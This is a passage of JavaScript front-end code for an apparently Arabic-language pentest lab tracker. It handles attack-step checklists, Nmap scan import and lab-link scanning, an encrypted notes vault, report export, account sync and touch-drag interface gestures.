        var secTotal = current.steps.filter(function (x) {
          return x.playbook === step.playbook;
        }).length;
        document.querySelectorAll('[data-section-count]').forEach(function (el) {
          if (el.dataset.sectionCount === step.playbook) {
            el.textContent = secDone + '/' + secTotal;
          }
        });
        break;
      }
      case 'delete-step':
        if (current) {
          current.steps = current.steps.filter(function (s) { return s.id !== btn.dataset.step; });
          save(); renderMachine(); translateActive();
        }
        break;
      case 'step-note': {
        if (!current) break;
        var st = current.steps.find(function (s) { return s.id === btn.dataset.step; });
        if (!st) break;
        openModal('<h2>ملاحظة على الخطوة</h2>' +
          '<p class="muted">' + esc(st.title) + '</p>' +
          '<div class="field"><label for="stepNote">ملاحظتك</label>' +
          '<textarea id="stepNote" placeholder="إيه اللي حصل؟ لقيت إيه؟">' + esc(st.note) + '</textarea></div>' +
          '<div class="modal-actions">' +
          '<button type="button" class="btn btn-primary" data-action="save-step-note" data-step="' + esc(st.id) + '">احفظ</button>' +
          '<button type="button" class="btn" data-action="close-modal">إلغاء</button></div>');
        break;
      }
      case 'save-step-note': {
        if (!current) break;
        var st2 = current.steps.find(function (s) { return s.id === btn.dataset.step; });
        if (st2) { st2.note = $('stepNote').value.trim(); save(); }
        closeModal(); renderMachine(); translateActive();
        break;
      }
      case 'add-step':
        openModal('<h2>خطوة من عندي</h2>' +
          '<div class="field"><label for="newStepTitle">اسم الخطوة *</label><input id="newStepTitle" type="text"></div>' +
          '<div class="field"><label for="newStepCmd">الأمر (استخدم {IP} مكان عنوان الماشين)</label>' +
          '<input id="newStepCmd" type="text" dir="ltr" placeholder="nmap -sV {IP}"></div>' +
          '<div class="field"><label for="newStepExpect">النتيجة المتوقعة</label><input id="newStepExpect" type="text"></div>' +
          '<div class="modal-actions">' +
          '<button type="button" class="btn btn-primary" data-action="save-step">ضيف الخطوة</button>' +
          '<button type="button" class="btn" data-action="close-modal">إلغاء</button></div>');
        break;
      case 'save-step': {
        if (!current) break;
        var title = $('newStepTitle').value.trim();
        if (!title) { toast('اكتب اسم الخطوة'); break; }
        current.steps.push({ id: uid(), playbook: 'خطواتي', title: title,
          cmd: $('newStepCmd').value.trim(), expect: $('newStepExpect').value.trim(),
          done: false, note: '' });
        save(); closeModal(); renderMachine(); translateActive();
        break;
      }
      case 'regen-steps':
        if (machine && confirm('أولّد خطوات الهجوم من الخدمات الحالية؟ الخطوات الحالية وتقدمك فيها هيتبدلوا.')) {
          machine.steps = stepsFromPlaybooks(machine.services);
          save(); renderView(); toast('اتولدت خطوات جديدة من الخدمات');
        }
        break;
      case 'report': if (machine) openReportModal(machine); break;
      case 'report-download':
        if (machine) {
          downloadText('cyberlab-' + machine.name.replace(/[^\w-]+/g, '_') + '-report.md',
            trText(L.buildReport(machine, state.profile.name, today())), 'text/markdown;charset=utf-8');
          toast('نزّل التقرير');
        }
        break;
      case 'report-copy':
        if (machine) copyText(trText(L.buildReport(machine, state.profile.name, today())), 'اتنسخ التقرير');
        break;
      case 'report-to-vault': {
        if (!machine) break;
        if (!state.vault.verifier) { closeModal(); go('vault'); toast('اعمل الخزنة الأول'); break; }
        if (!vaultSession.password) { closeModal(); go('vault'); toast('افتح الخزنة الأول وبعدين احفظ التقرير'); break; }
        vaultSession.notes.unshift({ id: uid(), title: 'تقرير: ' + machine.name,
          body: trText(L.buildReport(machine, state.profile.name, today())), date: today() });
        persistVaultNotes().then(function () {
          closeModal(); toast('اتحفظ التقرير في الخزنة المشفرة');
        }).catch(function () { toast('الحفظ في الخزنة فشل'); });
        break;
      }
      case 'analyze-scan': analyzeScan($('scanXml').value); break;
      case 'link-test':
        readLinkInputs();
        ui.linkBusy = true; renderScan();
        linkRequest('/ping', 'GET', null, function (status, body) {
          ui.linkBusy = false; renderScan();
          if (status === 200) {
            var info = {};
            try { info = JSON.parse(body); } catch (e) { /* ignore */ }
            toast(info.nmap
              ? 'متصل باللاب ✅ و Nmap جاهز للفحص'
              : 'متصل باللاب ✅ بس Nmap مش متثبت عليه');
          } else {
            toast(linkError(status, body));
          }
        });
        break;
      case 'link-scan':
        readLinkInputs();
        if (!state.settings.link.target) { toast('اكتب الهدف الأول'); break; }
        ui.linkBusy = true; renderScan();
        toast('بعت طلب الفحص للاب، استنى شوية…');
        linkRequest('/scan', 'POST', {
          target: state.settings.link.target,
          profile: state.settings.link.profile
        }, function (status, body) {
          ui.linkBusy = false;
          if (status === 200) { analyzeScan(body); }
          else { renderScan(); toast(linkError(status, body)); }
        });
        break;
      case 'link-last':
        readLinkInputs();
        ui.linkBusy = true; renderScan();
        linkRequest('/last', 'GET', null, function (status, body) {
          ui.linkBusy = false;
          if (status === 200) { analyzeScan(body); }
          else { renderScan(); toast(linkError(status, body)); }
        });
        break;
      case 'sample-scan': $('scanXml').value = SAMPLE_XML; analyzeScan(SAMPLE_XML); break;
      case 'upload-scan': importMode = 'scan'; $('importFile').click(); break;
      case 'host-to-machine': {
        var host = (ui.scanHosts || [])[Number(btn.dataset.host)];
        if (!host) break;
        var created = {
          id: uid(), name: host.hostname || ('جهاز ' + host.ip), ip: host.ip,
          os: host.os || '', difficulty: 'متوسطة', status: 'todo',
          notes: 'اتعملت من نتيجة فحص NetScope.', services: host.services,
          steps: stepsFromPlaybooks(host.services), createdAt: Date.now()
        };
        state.machines.push(created);
        ui.machineId = created.id;
        save(); go('machine');
        toast('اتعملت الماشين بخطوات هجوم جاهزة');
        break;
      }
      case 'vault-create': {
        var p1 = $('vaultNewPass').value, p2 = $('vaultNewPass2').value;
        if (p1.length < 12) { toast('كلمة المرور لازم 12 حرف على الأقل'); break; }
        if (p1 !== p2) { toast('كلمتين المرور مش زي بعض'); break; }
        vaultEncrypt(p1, VERIFIER_TEXT).then(function (box) {
          state.vault.verifier = box;
          state.vault.notes = [];
          vaultSession.password = p1;
          vaultSession.notes = [];
          return persistVaultNotes();
        }).then(function () {
          armVaultTimer(); renderVault(); translateActive();
          toast('الخزنة اتعملت واتفتحت');
        }).catch(function () { toast('التشفير مش متاح في المتصفح ده، جرّب نسخة الـAPK'); });
        break;
      }
      case 'vault-unlock': {
        var pass = $('vaultPass').value;
        if (!pass) { toast('اكتب كلمة المرور'); break; }
        openVaultWith(pass).catch(function () { toast('كلمة المرور غلط'); });
        break;
      }
      case 'vault-lock': lockVault(); break;
      case 'vault-export':
        downloadText('cyberlab-vault-encrypted-' + today() + '.json',
          JSON.stringify({ verifier: state.vault.verifier, notes: state.vault.notes }, null, 2),
          'application/json');
        toast('نزّلت نسخة الخزنة المشفرة');
        break;
      case 'vault-add-note':
        openModal('<h2>ملاحظة سرية</h2>' +
          '<div class="field"><label for="noteTitle">العنوان *</label><input id="noteTitle" type="text"></div>' +
          '<div class="field"><label for="noteBody">المحتوى</label><textarea id="noteBody" style="min-height:140px"></textarea></div>' +
          '<div class="modal-actions">' +
          '<button type="button" class="btn btn-primary" data-action="vault-save-note">احفظ مشفرة</button>' +
          '<button type="button" class="btn" data-action="close-modal">إلغاء</button></div>');
        break;
      case 'vault-save-note': {
        var nTitle = $('noteTitle').value.trim();
        if (!nTitle) { toast('اكتب عنوان الملاحظة'); break; }
        vaultSession.notes.unshift({ id: uid(), title: nTitle,
          body: $('noteBody').value, date: today() });
        persistVaultNotes().then(function () {
          armVaultTimer(); closeModal(); renderVault(); translateActive();
          toast('اتحفظت الملاحظة مشفرة');
        }).catch(function () { toast('الحفظ فشل'); });
        break;
      }
      case 'vault-copy-note': {
        var note = (vaultSession.notes || []).find(function (n) { return n.id === btn.dataset.note; });
        if (note) copyText(note.title + '\n' + note.body, 'اتنسخت الملاحظة');
        break;
      }
      case 'vault-delete-note':
        vaultSession.notes = (vaultSession.notes || [])
          .filter(function (n) { return n.id !== btn.dataset.note; });
        persistVaultNotes().then(function () { armVaultTimer(); renderVault(); translateActive(); });
        break;
      case 'theme':
        state.settings.theme = btn.dataset.theme;
        save(); applyScene(); renderSettings(); translateActive(); renderNav();
        translateActive();
        break;
      case 'graphics':
        state.settings.graphics = btn.dataset.graphics;
        save(); applyScene(); renderSettings(); translateActive();
        toast('الجرافيك بقى ' + btn.dataset.graphics);
        break;
      case 'set-lang':
        state.settings.lang = btn.dataset.lang === 'en' ? 'en' : 'ar';
        accountMessage = ''; profileMessage = '';
        save();
        renderView();
        toast(state.settings.lang === 'en' ? 'Language: English' : 'اللغة: العربية');
        break;
      case 'check-updates':
        if (window.AndroidBridge && window.AndroidBridge.checkForUpdates) {
          toast('بشيّك على GitHub…');
          window.AndroidBridge.checkForUpdates();
        } else {
          toast('التحديثات التلقائية شغالة في تطبيق الفون بس');
        }
        break;
      case 'save-profile':
        state.profile = { name: $('profileName').value.trim(),
          title: $('profileTitle').value.trim(), bio: $('profileBio').value.trim() };
        save(); renderSettings(); translateActive(); toast('اتحفظ البروفايل');
        break;
      case 'account-open': go('settings'); break;
      case 'account-signup': accountAuthAction('signup'); break;
      case 'account-login': accountAuthAction('login'); break;
      case 'account-reset': accountAuthAction('reset'); break;
      case 'account-resend': accountAuthAction('resend'); break;
      case 'account-logout': accountLogout(); break;
      case 'account-sync': syncNow(false); break;
      case 'profile-save': savePublicProfile(); break;
      case 'profile-avatar':
        captureProfileDraft();
        profileDraft.avatarEmoji = btn.dataset.emoji;
        renderProfile(); translateActive(); break;
      case 'profile-color':
        captureProfileDraft();
        profileDraft.avatarColor = btn.dataset.color;
        renderProfile(); translateActive(); break;
      case 'leaderboard-refresh':
        leaderboardState.loaded = false; fetchLeaderboard(); break;
      case 'export': exportData(); break;
      case 'import': importMode = 'backup'; $('importFile').click(); break;
      case 'reset':
        if (confirm('Reset هيمسح كل الماشينز والخزنة من الفون ده. هنزّل نسخة تقدم الأول (من غير الخزنة). أكمل؟')) {
          exportData();
          lockVault(true);
          var keepSettings = state.settings;
          state = seedState();
          state.settings = keepSettings;
          state.machines = [];
          state.vault = { verifier: null, notes: [], count: 0 };
          state.profile = { name: '', title: '', bio: '' };
          save(); applyScene(); go('dashboard');
          toast('اتعمل Reset');
        }
        break;
    }
  });

  $('quickAddTop').addEventListener('click', function () { openMachineModal(null); });

  window.__clBack = function () {
    if (drawerIsOpen()) { setDrawer(false); return true; }
    if (!$('modalBackdrop').classList.contains('hidden')) { closeModal(); return true; }
    if (ui.view === 'machine') { go('machines'); return true; }
    if (ui.view !== 'dashboard') { go('dashboard'); return true; }
    return false;
  };

  /* Drag machines by hand to reorder them; order is saved.
     Touch + pointer both handled for phone WebViews. */
  var dragState = null;
  function dragStart(handle, clientY) {
    var card = handle.closest('[data-machine-card]');
    if (!card) return false;
    dragState = { card: card, startY: clientY, moved: false };
    card.classList.add('dragging');
    return true;
  }
  function dragMove(clientY) {
    if (!dragState) return;
    var card = dragState.card;
    var dy = clientY - dragState.startY;
    if (Math.abs(dy) > 4) dragState.moved = true;
    card.style.transform = 'translateY(' + dy + 'px)';
    var siblings = Array.prototype.slice.call(
      card.parentElement.querySelectorAll('[data-machine-card]'));
    var rect = card.getBoundingClientRect();
    var center = rect.top + rect.height / 2;
    siblings.forEach(function (sib) {
      if (sib === card) return;
      var r = sib.getBoundingClientRect();
      var sibCenter = r.top + r.height / 2;
      var after = card.compareDocumentPosition(sib) &
        Node.DOCUMENT_POSITION_FOLLOWING;
      if (dy > 0 && after && center > sibCenter) {
        card.parentElement.insertBefore(sib, card);
        dragState.startY += r.height + 12;
        card.style.transform =
          'translateY(' + (clientY - dragState.startY) + 'px)';
      } else if (dy < 0 && !after && center < sibCenter) {
        card.parentElement.insertBefore(card, sib);
        dragState.startY -= r.height + 12;
        card.style.transform =
          'translateY(' + (clientY - dragState.startY) + 'px)';
      }
    });
  }
  function dragEnd() {
    if (!dragState) return;
    var card = dragState.card;
    card.classList.remove('dragging');
    card.style.transform = '';
    if (dragState.moved) {
      var order = Array.prototype.map.call(
        card.parentElement.querySelectorAll('[data-machine-card]'),
        function (el) { return el.dataset.machineCard; });
      var byId = {};
      state.machines.forEach(function (m) { byId[m.id] = m; });
      var reordered = order.map(function (id) { return byId[id]; })
        .filter(Boolean);
      state.machines.forEach(function (m) {
        if (order.indexOf(m.id) === -1) reordered.push(m);
      });
      state.machines = reordered;
      save();
      renderView();
      toast('اتحفظ ترتيب الماشينز');
    }
    dragState = null;
  }
  document.addEventListener('touchstart', function (e) {
    var handle = e.target.closest ? e.target.closest('[data-drag-machine]') : null;
    if (!handle) return;
    if (dragStart(handle, e.touches[0].clientY)) e.preventDefault();
  }, { passive: false });
  document.addEventListener('touchmove', function (e) {
    if (!dragState) return;
    e.preventDefault();
    dragMove(e.touches[0].clientY);
  }, { passive: false });
  document.addEventListener('touchend', dragEnd);
  document.addEventListener('touchcancel', dragEnd);
  document.addEventListener('pointerdown', function (e) {
    if (e.pointerType === 'touch') return;
    var handle = e.target.closest ? e.target.closest('[data-drag-machine]') : null;
    if (!handle) return;
    if (dragStart(handle, e.clientY)) e.preventDefault();
  });
  document.addEventListener('pointermove', function (e) {
    if (e.pointerType === 'touch' || !dragState) return;
    dragMove(e.clientY);
  });
  document.addEventListener('pointerup', function (e) {
    if (e.pointerType !== 'touch') dragEnd();
  });
  document.addEventListener('pointercancel', function (e) {
    if (e.pointerType !== 'touch') dragEnd();
  });

  /* ---------- side drawer: hamburger + finger-following drag ----------
     v2.6.0 only listened for touchend from a 28px edge, so Android's own
     edge gesture stole most pulls and the drawer jumped instead of moving
     with the finger. Now: a 56px pull strip plus a visible handle, the
     drawer tracks the finger via transform, and release settles by
     distance (about a third) or flick velocity. Pointer Events with
     capture where available, touch events as fallback. touch-action:
     pan-y (body + handle) keeps vertical scrolling native; we only
     preventDefault once the pull is clearly horizontal. */
  $('menuBtn').onclick = function () { setDrawer(!drawerIsOpen()); };
  $('drawerClose').onclick = function () { setDrawer(false); };
  $('drawerScrim').onclick = function () { setDrawer(false); };
  $('drawerHandle').onclick = function () { setDrawer(true); };
  document.addEventListener('click', function (e) {
    if (Date.now() < drawerState.suppressClickUntil && e.target.closest &&
        e.target.closest('#drawer,#drawerScrim,#drawerHandle')) {
      e.preventDefault(); e.stopPropagation();
    }
  }, true);

  function drawerDragEligible(x, target) {
    if (!$('modalBackdrop').classList.contains('hidden')) return false;
    if (!target || !target.closest) return false;
    if (target.closest('input,textarea,select,.modal,.chips,.cmd,' +
        '.report-box,[data-drag-machine],#menuBtn')) return false;
    if (drawerState.open) {
      return !!target.closest('#drawer,#drawerScrim,#drawerHandle');
    }
    return x <= 56 || !!target.closest('#drawerHandle');
  }
  function drawerDragStart(id, x, y, target) {
    if (drawerState.drag || !drawerDragEligible(x, target)) return;
    drawerState.drag = { id: id, x: x, y: y, lastX: x,
      lastT: Date.now(), vel: 0, startOpen: drawerState.open,
      startP: drawerState.progress, engaged: false, target: target };
  }
  function drawerDragMove(id, x, y, e) {
    var drag = drawerState.drag;
    if (!drag || drag.id !== id) return;
    var dx = x - drag.x, dy = y - drag.y;
    if (!drag.engaged) {
      if (Math.abs(dx) < 8) return;
      if (Math.abs(dy) > Math.abs(dx) * 1.15) { drawerState.drag = null; return; }
      if (!drag.startOpen && dx < 0) { drawerState.drag = null; return; }
      drag.engaged = true;
      $('drawer').classList.add('dragging');
      $('drawerScrim').classList.add('dragging');
      document.body.classList.add('drawer-dragging');
      clearTimeout(drawerState.hideScrimTimer);
      if (e && e.pointerId !== undefined && drag.target &&
          drag.target.setPointerCapture) {
        try { drag.target.setPointerCapture(e.pointerId); } catch (err) {}
      }
    }
    if (e && e.cancelable) e.preventDefault();
    var now = Date.now(), dt = now - drag.lastT;
    if (dt > 0) {
      var v = (x - drag.lastX) / dt;
      drag.vel = drag.vel * 0.55 + v * 0.45;
      drag.lastX = x; drag.lastT = now;
    }
    applyDrawerProgress(drag.startP + dx / drawerWidth());
  }
  function drawerDragEnd(id, cancelled) {
    var drag = drawerState.drag;
    if (!drag || drag.id !== id) return;
    drawerState.drag = null;
    if (!drag.engaged) return; /* plain tap: let the click through */
    drawerState.suppressClickUntil = Date.now() + 350;
    var p = drawerState.progress, open;
    if (cancelled) open = drag.startOpen;
    else if (drag.vel > 0.45) open = true;
    else if (drag.vel < -0.45) open = false;
    else if (drag.startOpen) open = p >= 2 / 3;
    else open = p > 1 / 3;
    settleDrawer(open);
  }
  if (window.PointerEvent) {
    document.addEventListener('pointerdown', function (e) {
      if (e.pointerType === 'mouse' && e.button !== 0) return;
      drawerDragStart(e.pointerId, e.clientX, e.clientY, e.target);
    });
    document.addEventListener('pointermove', function (e) {
      drawerDragMove(e.pointerId, e.clientX, e.clientY, e);
    }, { passive: false });
    document.addEventListener('pointerup', function (e) {
      drawerDragEnd(e.pointerId, false);
    });
    document.addEventListener('pointercancel', function (e) {
      drawerDragEnd(e.pointerId, true);
    });
  } else {
    document.addEventListener('touchstart', function (e) {
      var t = e.changedTouches[0];
      drawerDragStart(t.identifier, t.clientX, t.clientY, e.target);
    }, { passive: true });
    document.addEventListener('touchmove', function (e) {
      var t = e.changedTouches[0];
      drawerDragMove(t.identifier, t.clientX, t.clientY, e);
    }, { passive: false });
    document.addEventListener('touchend', function (e) {
      drawerDragEnd(e.changedTouches[0].identifier, false);
    }, { passive: true });
    document.addEventListener('touchcancel', function (e) {
      drawerDragEnd(e.changedTouches[0].identifier, true);
    }, { passive: true });
  }
  applyDrawerProgress(0);

  applyScene();
  go('dashboard');
  if (accountConfigured() && authSession) {
    var startSync = function () { syncNow(true); };
    if (window.requestIdleCallback) {
      requestIdleCallback(startSync, { timeout: 2500 });
    } else setTimeout(startSync, 1200);
  }
  /* Pause decorative scene work while the user is scrolling; the
     listener is passive and only toggles a class via rAF/timeout. */
  var scrollIdleTimer = null;
  var scrollTicking = false;
  window.addEventListener('scroll', function () {
    if (!scrollTicking) {
      scrollTicking = true;
      requestAnimationFrame(function () {
        document.body.classList.add('is-scrolling');
        scrollTicking = false;
      });
    }
    clearTimeout(scrollIdleTimer);
    scrollIdleTimer = setTimeout(function () {
      document.body.classList.remove('is-scrolling');
    }, 160);
  }, { passive: true });
})();
